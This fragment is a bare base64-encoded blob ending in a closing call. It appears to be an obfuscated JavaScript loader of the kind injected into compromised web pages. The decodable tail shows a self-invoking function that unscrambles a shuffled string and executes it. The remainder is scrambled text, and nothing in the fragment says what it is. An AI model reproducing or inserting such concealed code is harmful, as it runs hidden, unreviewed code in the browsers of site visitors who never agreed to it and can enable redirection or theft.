xRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
